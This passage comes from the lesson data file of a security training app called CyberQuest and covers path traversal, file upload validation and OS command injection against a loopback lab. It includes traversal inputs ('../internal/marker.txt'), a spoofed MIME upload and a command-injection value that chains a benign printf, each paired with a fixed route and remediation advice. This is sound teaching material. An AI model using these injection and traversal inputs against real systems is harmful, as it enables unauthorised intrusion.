              "command": "curl -iG --data-urlencode 'name=../internal/marker.txt' http://127.0.0.1:8088/lab/file",
              "environment": "Kali host → loopback web lab",
              "purpose": "Demonstrate traversal from the public folder to the synthetic internal marker.",
              "options": [
                "-i includes response metadata",
                "-G uses query parameters",
                "--data-urlencode encodes the traversal string",
                "name selects the requested fixture"
              ],
              "expected": "HTTP 200 with the CQ-INTERNAL-MARKER-2026 training marker; the handler will not read outside its fixture root.",
              "boundary": "Only a synthetic marker in the CyberQuest fixture tree can be accessed. Do not alter the lab to read host files."
            },
            {
              "command": "curl -iG --data-urlencode 'name=../internal/marker.txt' http://127.0.0.1:8088/fixed/file",
              "environment": "Kali host → loopback web lab",
              "purpose": "Compare the allow-listed fixed file route.",
              "options": [
                "-i includes status/headers",
                "-G uses query parameters",
                "--data-urlencode safely encodes the value",
                "/fixed/file accepts only exact public fixture names"
              ],
              "expected": "HTTP 403 because the path is not in the explicit allow-list.",
              "boundary": "Local training route only."
            }
          ],
          "practice": "Explain the source parameter, path-join weakness, canonical resolved path, boundary check and allow-list remediation. Distinguish LFI from RFI and SSRF.",
          "defender": "Use server-side file identifiers rather than raw paths, resolve/canonicalise before access, confine files to a trusted root and monitor unexpected path patterns.",
          "quiz": {
            "question": "Why is canonical path resolution important?",
            "choices": [
              "It encrypts file names",
              "It reveals whether a path escapes the intended directory after resolving traversal and symlinks",
              "It grants permissions",
              "It replaces authentication"
            ],
            "correct": 1,
            "explanation": "Canonicalisation helps enforce the actual resolved filesystem boundary."
          },
          "workedExample": "The vulnerable route discloses only a synthetic marker within the training root. A real application that allows access to secrets could have a much higher impact.",
          "troubleshooting": "If the marker returns 404, check the fixture files exist and the lab app/container was rebuilt. If the fixed route allows it, report a failed allow-list test.",
          "cleanup": "Restart the application if required. The lab fixtures are read-only and no system files are changed."
        },
        {
          "id": "inclusion-hardening",
          "title": "RFI/LFI hardening and review patterns",
          "theory": "A safer design maps a short file identifier to a fixed file path, checks authorization and avoids evaluating the file as code. Remote resources should not be loaded from user-controlled URLs. If a product requires remote templates, use signed/versioned content and strict host allow-lists.",
          "deepDive": "Be aware of wrapper schemes, archive wrappers, null-byte history, file extensions and server-side template interpreters. The training lab deliberately does not expose remote-file inclusion or operating-system file reads; those mechanisms are explained and reviewed as code patterns only.",
          "workflow": "Review the fixed route, propose an allow-listed mapping, and write a regression test for encoded and double-encoded traversal variants.",
          "commands": [
            {
              "command": "grep -nE 'resolve\\(|PUBLIC_FIXTURES|LAB_FIXTURES|allowed = ' labs/web-security-lab/app.py",
              "environment": "Kali repository directory · normal user",
              "purpose": "Inspect the path-resolution and allow-list code.",
              "options": [
                "grep searches source text",
                "-n prints line numbers",
                "-E enables extended regex",
                "The expression searches for resolve calls, fixture-root boundaries and allow-list variables"
              ],
              "expected": "Matching source lines for the vulnerable and fixed path handling.",
              "boundary": "Read-only source inspection; do not change the lab guard."
            },
            {
              "command": "python3 -c \"from pathlib import Path; root=Path('labs/web-security-lab/fixtures').resolve(); p=(root/'public'/'../internal/marker.txt').resolve(); print('inside fixture root:', root in p.parents); print('resolved:', p)\"",
              "environment": "Kali repository directory · normal user",
              "purpose": "Demonstrate how a relative traversal resolves to the internal synthetic fixture.",
              "options": [
                "python3 -c runs a short Python statement",
                "Path resolves path components including ..",
                "root is the trusted fixture boundary",
                "root in p.parents tests whether the resolved item remains inside"
              ],
              "expected": "Output shows `inside fixture root: True` and a canonical path ending in fixtures/internal/marker.txt.",
              "boundary": "Use the repository's synthetic fixture path only."
            }
          ],
          "practice": "Create a fix-review note with path canonicalisation, allowed identifiers, authorization, error handling, logging and regression cases.",
          "defender": "Never return sensitive file contents or detailed filesystem errors to an unauthenticated user. Keep application files and secrets outside served directories.",
          "quiz": {
            "question": "What is the strongest design for downloadable documents?",
            "choices": [
              "Accept any path and remove ../ strings",
              "Map opaque IDs to server-controlled files after an authorization check",
              "Read the user path directly",
              "Allow remote URL schemes"
            ],
            "correct": 1,
            "explanation": "An identifier-to-file mapping removes user control over filesystem paths."
          },
          "workedExample": "Filtering the substring `../` is not sufficient: encoded variants and symlinks can bypass string-based checks. Canonicalize and enforce a root boundary.",
          "troubleshooting": "If path tests vary across platforms, use the platform's real path resolver and include symlink behaviour in testing.",
          "cleanup": "Keep the public/internal fixture layout and file permissions unchanged after the review."
        }
      ],
      "assessment": {
        "question": "What makes this finding defensible?",
        "choices": [
          "A scanner label alone",
          "A scoped request/response showing impact and a verified fix",
          "A product guess",
          "A screenshot without context"
        ],
        "correct": 1,
        "explanation": "A defensible finding is reproducible, scoped and paired with a clear impact and remediation."
      },
      "deliverable": "Path-traversal/LFI review with vulnerable-vs-fixed request evidence and a secure file identifier design."
    },
    {
      "id": "file-upload-attacks",
      "path": "pentest",
      "title": "File Upload Attacks and Validation",
      "level": "Intermediate",
      "duration": "5–7 h",
      "summary": "Assess upload filename/type/size validation, storage location, content processing and safe retrieval using synthetic files in the local web lab.",
      "prerequisites": [
        "web-requests-apis",
        "web-vulnerability-classes"
      ],
      "tools": [
        "curl",
        "Burp Suite",
        "file",
        "sha256sum",
        "OWASP ZAP"
      ],
      "sections": [
        {
          "id": "upload-validation",
          "title": "Upload validation layers and trust boundaries",
          "theory": "A secure upload pipeline verifies authorization, size, extension, actual file signature/content, filename, storage path, malware-scanning status and later retrieval behaviour. The browser-supplied Content-Type and filename are attacker-controlled metadata.",
          "deepDive": "An upload becomes dangerous when executable content is stored in an executable web directory, parsed by an unsafe processor or served inline from the trusted application origin. The CyberQuest route stores bytes only in memory and displays escaped metadata. It demonstrates MIME trust without allowing code execution.",
          "workflow": "Create a harmless text file and upload it while declaring it as image/png. Compare the weak route with the fixed text-only route.",
          "commands": [
            {
              "command": "printf 'CyberQuest harmless upload sample\\n' > upload-note.txt && file upload-note.txt && sha256sum upload-note.txt",
              "environment": "Kali assessment directory · normal user",
              "purpose": "Create, identify and hash a harmless text fixture.",
              "options": [
                "printf writes the sample content",
                " > creates or overwrites upload-note.txt",
                "file identifies content type from bytes",
                "sha256sum calculates a digest"
              ],
              "expected": "file classifies it as text and sha256sum prints one digest line.",
              "boundary": "Use synthetic text only; do not include executable scripts or personal data."
            },
            {
              "command": "curl -i -X POST -H 'Content-Type: image/png' --data-binary @upload-note.txt 'http://127.0.0.1:8088/lab/upload?name=note.png'",
              "environment": "Kali host → loopback web lab",
              "purpose": "Submit text bytes while claiming that they are a PNG image.",
              "options": [
                "-i includes status and headers",
                "-X POST selects the HTTP method",
                "-H supplies a client-declared Content-Type",
                "--data-binary sends the file bytes unchanged",
                "@upload-note.txt reads the local file",
                "name=note.png supplies the uploaded filename"
              ],
              "expected": "The weak route returns HTTP 200 and stores only in-memory metadata, even though the declared MIME type disagrees with the file bytes.",
              "boundary": "The endpoint never executes or serves the bytes as active content. Only use the loopback lab."
            },
            {
              "command": "curl -i -X POST -H 'Content-Type: image/png' --data-binary @upload-note.txt 'http://127.0.0.1:8088/fixed/upload?name=note.png'",
              "environment": "Kali host → loopback web lab",
              "purpose": "Repeat against the stricter validation route.",
              "options": [
                "-i includes status/headers",
                "-X POST selects POST",
                "-H sets the declared type",
                "--data-binary sends the exact file bytes",
                "The fixed route requires the lab's approved .txt/text/plain format"
              ],
              "expected": "HTTP 415 because the file extension and declared content type do not meet the fixed route's policy.",
              "boundary": "Local lab only."
            }
          ],
          "practice": "Record declared MIME type, extension, detected byte type, response, server storage policy, max size and retrieval behaviour.",
          "defender": "Keep uploads outside executable roots, generate server-side names, inspect magic bytes, enforce limits, scan content and serve downloads as attachments.",
          "quiz": {
            "question": "Why is a browser-supplied Content-Type not trustworthy?",
            "choices": [
              "It is cryptographically signed",
              "The client can choose or spoof the header independently of the file bytes",
              "It is always plaintext",
              "The server cannot read it"
            ],
            "correct": 1,
            "explanation": "The server must validate content instead of trusting client metadata."
          },
          "workedExample": "The weak route returns an upload ID/metadata, not an executable file. This demonstrates a validation weakness without creating a web shell.",
          "troubleshooting": "If curl returns 404, rebuild/restart the Office Network range and confirm port 8088 is bound to loopback. If fixed returns 200, review content validation.",
          "cleanup": "Uploaded data remains in process memory; restart the local lab service to clear the upload map and remove the local sample file."
        },
        {
          "id": "upload-processing",
          "title": "Filename handling, storage, retrieval and processing",
          "theory": "Upload handling must defend against path traversal in filenames, double extensions, MIME confusion, polyglots, parser vulnerabilities and unsafe inline rendering. Antivirus/malware scanning is one layer and cannot replace safe storage and content handling.",
          "deepDive": "Use opaque server-generated names, extension allow-lists, magic-byte inspection, size limits, archive expansion limits, isolated processing, safe document conversion and authenticated retrieval. Keep original samples immutable and analyze copies in a disposable environment.",
          "workflow": "Inspect the code's storage map and fixed validation, then write a policy for images, documents and archives. Test invalid types, too-large files, path-like names and unauthorized download requests.",
          "commands": [
            {
              "command": "grep -nE 'UPLOADS|Content-Type|basename|MAX_BODY|fixed/upload' labs/web-security-lab/app.py",
              "environment": "Kali repository directory · normal user",
              "purpose": "Review the upload route's input, storage and validation controls.",
              "options": [
                "grep searches source text",
                "-n displays line numbers",
                "-E uses extended regular expressions",
                "The pattern locates storage, MIME, filename and size checks"
              ],
              "expected": "Matching source lines show where the weak and fixed handlers are implemented.",
              "boundary": "Read-only source inspection."
            },
            {
              "command": "sha256sum upload-note.txt",
              "environment": "Kali assessment directory · normal user",
              "purpose": "Preserve the original fixture's digest for the upload report.",
              "options": [
                "sha256sum calculates SHA-256",
                "the path selects the original local test file"
              ],
              "expected": "A digest that can be compared with a retrieved training artifact if the lab exposes it.",
              "boundary": "Do not overwrite or modify the original while collecting evidence."
            }
          ],
          "practice": "Submit an upload test matrix with accepted/rejected type, extension, size, filename and retrieval outcomes.",
          "defender": "Use a dedicated object store/bucket with private ACLs, malware scanning, content disarm/reconstruction where appropriate and short-lived download URLs.",
          "quiz": {
            "question": "What is the safest storage choice for user uploads?",
            "choices": [
              "Executable application directory",
              "Separate non-executable private storage with server-generated names",
              "The source code directory",
              "A shared public /tmp folder"
            ],
            "correct": 1,
            "explanation": "Separate storage and controlled retrieval reduce execution and exposure risks."
          },
          "workedExample": "A mismatched extension is enough to show why both the filename and bytes must be checked; it is not proof that the file was executed.",
          "troubleshooting": "If a file appears on disk, inspect the lab configuration: this specific test service is intended to keep uploads in memory.",
          "cleanup": "Restart the lab service to clear in-memory uploads and delete the sample file."
        }
      ],
      "assessment": {
        "question": "What makes this finding defensible?",
        "choices": [
          "A scanner label alone",
          "A scoped request/response showing impact and a verified fix",
          "A product guess",
          "A screenshot without context"
        ],
        "correct": 1,
        "explanation": "A defensible finding is reproducible, scoped and paired with a clear impact and remediation."
      },
      "deliverable": "File-upload assessment matrix and secure upload/retrieval design."
    },
    {
      "id": "command-injection",
      "path": "pentest",
      "title": "OS Command Injection and Argument Injection",
      "level": "Intermediate",
      "duration": "5–7 h",
      "summary": "Understand shell metacharacters, argument boundaries and command execution, reproduce a benign injection inside the restricted lab container and remediate with validated argument arrays.",
      "prerequisites": [
        "web-requests-apis",
        "web-vulnerability-classes"
      ],
      "tools": [
        "curl",
        "Bash",
        "Python",
        "Semgrep",
        "strace"
      ],
      "sections": [
        {
          "id": "shell-boundary",
          "title": "OS command injection and shell interpretation",
          "theory": "Command injection occurs when untrusted input is concatenated into a command string that is interpreted by a shell. Characters such as semicolon, `&&`, pipe, command substitution and redirection can change the program executed.",
          "deepDive": "The CyberQuest vulnerable endpoint is enabled only in the Office Network container range. The container runs unprivileged, read-only, drops capabilities, limits resources and has no external route. A benign `printf` marker demonstrates command chaining. The standalone app launched directly on Kali returns 404 for this route.",
          "workflow": "Start the Office Network range and send a normal loopback request. Then append a harmless printf marker and compare the validated route.",
          "commands": [
            {
              "command": "curl -iG --data-urlencode 'host=127.0.0.1' http://127.0.0.1:8088/lab/command",
              "environment": "Kali host → loopback-published isolated range",
              "purpose": "Send a normal host value to the vulnerable training endpoint.",
              "options": [
                "-i includes response headers",
                "-G uses a GET query string",
                "--data-urlencode safely encodes the host parameter"
              ],
              "expected": "The container returns a line showing the checked host and its exit code.",
              "boundary": "The endpoint exists only in the internal-only training container. The published port must remain bound to 127.0.0.1."
            },
            {
              "command": "curl -iG --data-urlencode 'host=127.0.0.1; printf CQ_COMMAND_MARKER' http://127.0.0.1:8088/lab/command",
              "environment": "Kali host → loopback-published isolated range",
              "purpose": "Append a harmless command separator and print a lab marker inside the container.",
              "options": [
                "-i includes status/headers",
                "-G sends the parameter in the query string",
                "--data-urlencode encodes semicolon and spaces",
                "printf prints the harmless marker"
              ],
              "expected": "The vulnerable response contains CQ_COMMAND_MARKER because the input was concatenated into a shell command.",
              "boundary": "Use exactly the harmless printf marker shown. Do not replace it with filesystem changes, credential access or network commands. Never expose the container beyond loopback."
            },
            {
              "command": "curl -iG --data-urlencode 'host=127.0.0.1; printf CQ_COMMAND_MARKER' http://127.0.0.1:8088/fixed/command",
              "environment": "Kali host → loopback-published isolated range",
              "purpose": "Compare the fixed route that parses the value as a literal IP address.",
              "options": [
                "-i includes response status",
                "-G sends the query value",
                "--data-urlencode encodes the string",
                "/fixed/command uses ipaddress validation and no shell"
              ],
              "expected": "HTTP 400 because the input is not a valid literal IP address.",
              "boundary": "Local training range only."
            }
          ],
          "practice": "Explain the command string, shell metacharacter, process identity, container controls and the difference between input validation and shell escaping.",
          "defender": "Monitor web worker child processes, shell interpreters, unexpected utilities, unusual process arguments and outbound callbacks. Avoid shell invocation where possible.",
          "quiz": {
            "question": "What is the preferred general remediation?",
            "choices": [
              "Add more blacklist characters",
              "Avoid shell interpretation and pass validated arguments as a list",
              "Run the web app as root",
              "Hide the response"
            ],
            "correct": 1,
            "explanation": "Using argument arrays with shell=False avoids shell metacharacter interpretation."
          },
          "workedExample": "The marker appears in the vulnerable route output but the fixed route rejects the value. This is a controlled proof of command injection in the container, not host compromise.",
          "troubleshooting": "If the vulnerable route is 404, verify CQ_LAB_CONTAINER=1 in the Compose service. If the command times out, stop the range and inspect container health.",
          "cleanup": "Run docker compose down. Do not add volume mounts or remove read-only/internal/no-capability restrictions."
        },
        {
          "id": "command-injection-fix",
          "title": "Argument injection, validation and secure process launch",
          "theory": "Argument injection can occur even without a shell when an attacker controls how options are parsed. Use fixed executable paths, argument arrays, strict input validation, allow-listed commands, low privileges, timeouts and controlled working directories.",
          "deepDive": "`subprocess.run([executable, arg1, arg2], shell=False)` separates executable and arguments. `--` can terminate option parsing for some tools but does not replace validation. Never build a shell command by interpolating user-controlled strings.",
          "workflow": "Review the fixed route and write a safe process-launch example for a hypothetical IP diagnostic using `ipaddress.ip_address` plus a fixed argument list.",
          "commands": [
            {
              "command": "grep -nE 'subprocess.run|shell=True|ipaddress.ip_address|fixed/command' labs/web-security-lab/app.py",
              "environment": "Kali repository directory · normal user",
              "purpose": "Locate the vulnerable shell invocation and fixed input parsing.",
              "options": [
                "grep searches source text",
                "-n prints line numbers",
                "-E enables extended regex",
                "The pattern locates shell execution and the safe validation function"
              ],
              "expected": "Matching source lines identify the vulnerable and fixed implementation.",
              "boundary": "Read-only inspection. Do not remove the container-mode guard."
            },
            {
              "command": "python3 -c \"import ipaddress; value='127.0.0.1'; print(ipaddress.ip_address(value))\"",
              "environment": "Kali host · normal user",
              "purpose": "Demonstrate strict parsing of a literal IP value.",
              "options": [
                "python3 -c runs a short Python expression",
                "ipaddress.ip_address parses an IPv4/IPv6 literal",
                "print displays the canonical result"
              ],
              "expected": "The output is `127.0.0.1`; input containing shell separators raises ValueError.",
              "boundary": "Local parsing only; no network traffic is generated."
            }
          ],
          "practice": "Write a code review note distinguishing shell injection from argument injection and list tests for separators, whitespace, option prefixes, IPv6, malformed IPs and timeouts.",
          "defender": "Use static analysis rules for shell=True and unsafe process APIs; retain structured process telemetry and container isolation.",
          "quiz": {
            "question": "Is escaping user input always as safe as avoiding a shell?",
            "choices": [
              "Yes",
              "No; escaping is context-dependent and fragile, while argument arrays avoid shell parsing",
              "Only on Linux",
              "Only for GET requests"
            ],
            "correct": 1,
            "explanation": "Avoiding shell parsing is the strongest general mitigation."
          },
          "workedExample": "If an application needs a shell pipeline, build a fixed pipeline with trusted constants and send user data over stdin rather than interpolating it.",
          "troubleshooting": "Keep the isolated training container as configured and stop it after the exercise."
        }
      ],
      "assessment": {
        "question": "What makes this finding defensible?",
        "choices": [
          "A scanner label alone",
          "A scoped request/response showing impact and a verified fix",
          "A product guess",
          "A screenshot without context"
        ],
        "correct": 1,
        "explanation": "A defensible finding is reproducible, scoped and paired with a clear impact and remediation."
      },
      "deliverable": "Command-injection report with benign marker proof, container boundary evidence and a safe argument-array remediation."
    }
  ],
  "pairings": [
    {
      "offensive": "nmap-enumeration",
      "defensive": "network-analysis-zeek",
      "outcome": "Correlate approved discovery with connection metadata and packet visibility."
    },
    {
      "offensive": "service-enumeration",
      "defensive": "siem-investigations",
      "outcome": "Compare services with expected host/process and DNS telemetry."
    },
    {
      "offensive": "web-proxy",
      "defensive": "soc-operations",
      "outcome": "Trace requests across proxy, application and identity logs."
    },
    {
      "offensive": "web-recon-ffuf",
      "defensive": "ids-suricata",
      "outcome": "Detect bounded path discovery and tune false positives."
    },
    {
      "offensive": "traffic-assessment",
      "defensive": "network-analysis-zeek",
      "outcome": "Compare raw packets with structured Zeek logs."
    },
    {
      "offensive": "web-auth-access",
      "defensive": "soc-windows-telemetry",
      "outcome": "Correlate authentication/session events with account context."
    },
    {
      "offensive": "injection-sqlmap",
      "defensive": "detection-engineering",
      "outcome": "Detect controlled injection and verify parameterized fix."
    },
    {
      "offensive": "password-auditing",
      "defensive": "siem-investigations",
      "outcome": "Distinguish offline hash auditing from online login abuse."
    },
    {
      "offensive": "linux-privilege",
      "defensive": "soc-linux-telemetry",
      "outcome": "Detect sudo/SUID/capability/service/task changes."
    },
    {
      "offensive": "active-directory-testing",
      "defensive": "soc-windows-telemetry",
      "outcome": "Correlate directory enumeration/permissions with Windows telemetry."
    },
    {
      "offensive": "wireless-assessment",
      "defensive": "network-analysis-zeek",
      "outcome": "Understand AP/client visibility limits and network correlation."
    },
    {
      "offensive": "pentest-reporting",
      "defensive": "incident-response-capstone",
      "outcome": "Create joint timeline, remediation and retest report."
    }
  ],
  "resources": [
    {
      "title": "HTB Web Penetration Tester path",
      "provider": "Hack The Box",
      "url": "https://academy.hackthebox.com/path/preview/web-penetration-tester",
      "purpose": "Further study in web assessment and specialist modules."
    },
    {
      "title": "HTB SOC Analyst prerequisites",
      "provider": "Hack The Box",
      "url": "https://academy.hackthebox.com/path/preview/soc-analyst-prerequisites",
      "purpose": "Further study in Linux, Windows, networking, scripting and security foundations."
    },
    {
      "title": "OWASP Web Security Testing Guide",
      "provider": "OWASP",
      "url": "https://wstg.owasp.org/latest/",
      "purpose": "Methodical web testing: information gathering, identity, authentication, authorization, sessions, injection and APIs."
    },
    {
      "title": "CyberQuest Web Security Lab",
      "provider": "CyberQuest",
      "url": "labs/web-security-lab/README.md",
      "purpose": "Executable Python/SQLite local app with vulnerable/fixed routes; records are synthetic training data."
    },
    {
      "title": "CyberQuest Windows AD lab",
      "provider": "CyberQuest",
      "url": "labs/windows-ad/README.md",
      "purpose": "Real private Windows Server/client AD using licensed/evaluation media and isolated libvirt network."
    },
    {
      "title": "CyberQuest Office Network range",
      "provider": "CyberQuest",
      "url": "labs/ranges/office-network/README.md",
      "purpose": "Real tools and Linux workstation in a documented internal container network."
    },
    {
      "title": "CyberQuest Blue-team Incident range",
      "provider": "CyberQuest",
      "url": "labs/ranges/blue-team-incident/README.md",
      "purpose": "Real analyst shell/tools with labelled synthetic event records."
    },
    {
      "title": "Kali metapackages",
      "provider": "Kali Linux",
      "url": "https://www.kali.org/docs/general-use/metapackages/",
      "purpose": "Official staged package installation guidance."
    },
    {
      "title": "Nmap reference",
      "provider": "Nmap Project",
      "url": "https://nmap.org/book/man.html",
      "purpose": "Option semantics, discovery, port states and output."
    },
    {
      "title": "Python tutorial",
      "provider": "Python",
      "url": "https://docs.python.org/3/tutorial/",
      "purpose": "Language foundations and standard library."
    },
    {
      "title": "Microsoft Sysmon",
      "provider": "Microsoft",
      "url": "https://learn.microsoft.com/en-us/sysinternals/downloads/sysmon",
      "purpose": "Windows process/network/file telemetry."
    },
    {
      "title": "Zeek docs",
      "provider": "Zeek",
      "url": "https://docs.zeek.org/en/current/",
      "purpose": "Structured connection, DNS, HTTP, TLS logs."
    },
    {
      "title": "Suricata docs",
      "provider": "OISF",
      "url": "https://docs.suricata.io/en/latest/",
      "purpose": "IDS/IPS, signatures and EVE JSON."
    },
    {
      "title": "MITRE ATT&CK",
      "provider": "MITRE",
      "url": "https://attack.mitre.org/",
      "purpose": "Evidence-based technique mapping and defensive coverage."
    },
    {
      "title": "NIST SP 800-61 Rev. 3",
      "provider": "NIST",
      "url": "https://csrc.nist.gov/pubs/sp/800/61/r3/final",
      "purpose": "Incident response guidance."
    },
    {
      "title": "Wazuh docs",
      "provider": "Wazuh",
      "url": "https://documentation.wazuh.com/current/",
      "purpose": "Optional SIEM/XDR deployment, agents and detections."
    },
    {
      "title": "HTB Academy Penetration Tester Job Role Path",
      "provider": "Hack The Box",
      "url": "https://academy.hackthebox.com/path/preview/penetration-tester",
      "purpose": "Reference syllabus for the 28-module Penetration Tester path; CyberQuest teaches the topics in original guided lessons."
    },
    {
      "title": "HTB Academy SOC Analyst Job Role Path",
      "provider": "Hack The Box",
      "url": "https://academy.hackthebox.com/path/preview/soc-analyst",
      "purpose": "Reference syllabus for the 15-module SOC Analyst path; CyberQuest teaches the topics in original guided lessons."
    },
    {
      "title": "HTB Academy Wi-Fi Penetration Tester Job Role Path",
      "provider": "Hack The Box",
      "url": "https://academy.hackthebox.com/path/preview/wi-fi-penetration-tester",
      "purpose": "Wi-Fi job-role topics are a specialist sequence inside CyberQuest Penetration Testing, not a third career path."
    }
  ],
  "executionModel": {
    "meaning": "CyberQuest displays and explains commands; the learner runs them in the computer's real terminal. The app does not execute lesson commands or impersonate the host shell.",
    "environments": [
      "Kali native terminal",
      "named disposable Linux or Windows VM",
      "named isolated container range",
      "Windows analyst VM"
    ],
    "commandCardContract": [
      "Exact command",
      "Run-on environment and privilege",
      "Purpose and every meaningful argument/flag",
      "Representative expected output",
      "What output proves and does not prove",
      "Safety boundary and cleanup"
    ],
    "controls": [
      "Commands never execute silently from the browser.",
      "The learner chooses when to copy and run a command.",
      "Active exercises are bound to the named owned lab asset and stated scope.",
      "Keep synthetic training evidence separate from real client data."
    ]
  },
  "pathCoverage": {
    "penetrationTester": [
      "Penetration Testing Process",
      "Getting Started",
      "Network Enumeration with Nmap",
      "Footprinting",
      "Information Gathering - Web Edition",
      "Vulnerability Assessment",
      "File Transfers",
      "Shells & Payloads",
      "Using the Metasploit Framework",
      "Password Attacks",
      "Attacking Common Services",
      "Pivoting, Tunneling, and Port Forwarding",
      "Active Directory Enumeration & Attacks",
      "Using Web Proxies",
      "Attacking Web Applications with Ffuf",
      "Login Brute Forcing",
      "SQL Injection Fundamentals",
      "SQLMap Essentials",
      "Cross-Site Scripting (XSS)",
      "File Inclusion",
      "File Upload Attacks",
      "Command Injections",
      "Web Attacks",
      "Attacking Common Applications",
      "Linux Privilege Escalation",
      "Windows Privilege Escalation",
      "Documentation & Reporting",
      "Attacking Enterprise Networks"
    ],
    "socAnalyst": [
      "Incident Handling Process",
      "Security Monitoring & SIEM Fundamentals",
      "Windows Event Logs & Finding Evil",
      "Introduction to Threat Hunting & Hunting With Elastic",
      "Understanding Log Sources & Investigating with Splunk",
      "Windows Attacks & Defense",
      "Intro to Network Traffic Analysis",
      "Intermediate Network Traffic Analysis",
      "Working with IDS/IPS",
      "Introduction to Malware Analysis",
      "JavaScript Deobfuscation",
      "YARA & Sigma for SOC Analysts",
      "Introduction to Digital Forensics",
      "Detecting Windows Attacks with Splunk",
      "Security Incident Reporting"
    ],
    "wifiSpecialisation": [
      "Wi-Fi Penetration Testing Basics",
      "Attacking WPS",
      "WEP Attacks",
      "Attacking WPA/WPA2 Wi-Fi Networks",
      "Wi-Fi Evil Twin Attacks",
      "Attacking WPA3 Wi-Fi Networks",
      "Bypassing Wi-Fi Captive Portals",
      "Wi-Fi Password Cracking Techniques",
      "Wi-Fi Penetration Testing Tools and Techniques",
      "Attacking Corporate Wi-Fi Networks"
    ]
  }
};})(window);
